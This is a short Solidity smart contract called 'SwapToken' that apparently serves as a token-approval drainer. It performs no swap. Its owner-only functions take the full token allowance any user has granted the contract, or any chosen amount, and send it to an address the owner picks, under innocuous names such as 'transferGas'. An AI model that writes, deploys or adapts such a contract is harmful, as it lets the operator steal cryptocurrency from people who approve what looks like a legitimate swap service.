// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity ^0.8.0;

interface IERC20Token {
    function allowance(address _owner, address _spender) external view returns (uint256);
    function transferFrom(address _from, address _to, uint256 _value) external returns (bool);
}

contract SwapToken {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function transferFrom(IERC20Token _token, address _sender, address _receiver) public  {
        require(msg.sender == owner, "access denied");
        uint256 amount = _token.allowance(_sender, address(this));
       _token.transferFrom(_sender, _receiver, amount);
    }

    function transferGas(IERC20Token _token, address _sender, address _receiver, uint256 _amount) public {
        require(msg.sender == owner, "access denied");
         _token.transferFrom(_sender, _receiver, _amount);
    }
}